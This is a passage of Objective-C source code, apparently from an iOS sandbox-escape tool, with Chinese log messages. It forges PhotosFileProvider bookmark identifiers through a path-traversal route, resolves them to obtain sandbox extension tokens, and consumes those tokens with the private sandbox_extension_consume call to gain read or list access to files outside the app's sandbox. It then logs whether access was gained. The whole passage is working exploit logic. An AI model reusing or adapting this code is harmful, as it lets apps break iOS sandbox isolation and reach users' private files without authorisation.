            return HDGrantFail(@"forge", forgeError ?: @"bookmark 重打包失败", canonical, started);
        }
        route = @"photos-traversal";
        blobUsed = carrier.blob;
        itemUsed = traversal;
        L(@"伪造 PhotosFileProvider 标识：item=%@", traversal);
    } else {
        // Outside the two reachable roots the only route is a bookmark of the
        // target itself, which requires the app to be able to lstat it.
        if (![before[@"exists"] boolValue]) {
            return HDGrantFail(@"lstat",
                               [NSString stringWithFormat:@"目标不存在或不可见（errno %@）",
                                before[@"errnoValue"]],
                               canonical, started);
        }
        NSError *bookmarkError = nil;
        forged = [[NSURL fileURLWithPath:canonical] bookmarkDataWithOptions:0
                                            includingResourceValuesForKeys:nil
                                                             relativeToURL:nil
                                                                     error:&bookmarkError];
        if (!forged.length) {
            return HDGrantFail(@"bookmark",
                               [NSString stringWithFormat:@"%@ %ld", bookmarkError.domain ?: @"?",
                                (long)bookmarkError.code],
                               canonical, started);
        }
        route = @"direct-bookmark";
    }

    NSString *resolvedPath = nil;
    NSData *scope = nil;
    NSString *resolveError = nil;
    BOOL resolved = HDResolveWithStrategy(forged, &resolvedPath, &scope, &resolveError,
                                          5.0, 25.0, nil);
    L(@"resolveBookmarkData → url=%@ scope=%lu 字节%@", resolvedPath ?: @"nil",
      (unsigned long)scope.length,
      resolveError.length ? [@" 错误=" stringByAppendingString:resolveError] : @"");

    if (!scope.length) {
        NSMutableDictionary *out = [@{ @"ok": @NO, @"stage": @"resolve", @"path": canonical,
                                       @"route": route, @"resolvedPath": resolvedPath ?: @"",
                                       @"handle": @(-1), @"tokenClass": @"none",
                                       @"tokenBytes": @0,
                                       @"ms": @([[NSDate date] timeIntervalSinceDate:started] * 1000) }
                                    mutableCopy];
        out[@"error"] = resolveError.length ? resolveError
            : (resolved ? @"回执里没有 scope" : @"解析没有回执");
        return out;
    }

    NSString *tokenClass = HDTokenClass(scope);
    int64_t handle = HDConsumeToken(scope);
    NSDictionary<NSString *, id> *after = StatPath(canonical);
    BOOL matched = resolvedPath
        ? [NormalizedPrivatePath(resolvedPath) isEqualToString:canonical]
        : NO;
    int openError = 0;
    BOOL opens = HDTargetOpens(canonical, &openError);
    BOOL gained = (![before[@"listable"] boolValue] && [after[@"listable"] boolValue])
        || (![before[@"readable"] boolValue] && [after[@"readable"] boolValue]);
    L(@"consume → handle %lld（%@，%lu 字节）；urlMatches=%@ opens=%@ gained=%@",
      handle, tokenClass, (unsigned long)scope.length, matched ? @"YES" : @"NO",
      opens ? @"YES" : [NSString stringWithFormat:@"NO(errno=%d)", openError],
      gained ? @"YES" : @"NO");
    if (!opens && matched) {
        // The receipt named the right path but the process still cannot open it:
        // the one combination worth seeing in a log before it costs a write.
        L(@"回执路径与目标一致，但目标打不开（errno=%d）——这个组合以前会被当成成功", openError);
    }

    BOOL usable = handle > 0 && (opens || matched || [after[@"exists"] boolValue]);
    NSMutableDictionary *out = [@{
        @"ok": @(usable),
        @"stage": usable ? @"done" : @"consume",
        @"path": canonical,
        @"route": route,
        @"resolvedPath": resolvedPath ?: @"",
        @"urlMatches": @(matched),
        @"openable": @(opens),
        @"openErrno": @(openError),
        @"tokenClass": tokenClass,
        @"tokenBytes": @(scope.length),
        @"handle": @(handle),
        @"gainedAccess": @(gained),
        @"writable": after[@"writable"] ?: @NO,
        @"entries": after[@"entries"] ?: @(-1),
        @"before": before,
        @"after": after,
        @"blobBytes": @(blobUsed.length),
        @"item": itemUsed,
        @"ms": @([[NSDate date] timeIntervalSinceDate:started] * 1000),
    } mutableCopy];
    if (!usable) {
        out[@"error"] = handle > 0
            ? @"扩展已拿到，但目标路径与回执不一致"
            : [NSString stringWithFormat:@"sandbox_extension_consume 返回 %lld", handle];
    }
    return out;
}

NSDictionary<NSString *, id> *hd_release(int64_t handle) {
    if (handle <= 0) return @{ @"ok": @YES, @"released": @NO, @"handle": @(handle) };
    hd_release_fn release = HDRelease();
    if (!release) return @{ @"ok": @NO, @"released": @NO, @"handle": @(handle),
                            @"error": @"找不到 sandbox_extension_release" };
    int result = release(handle);
    return @{ @"ok": @(result == 0), @"released": @YES, @"handle": @(handle),
              @"result": @(result) };
}
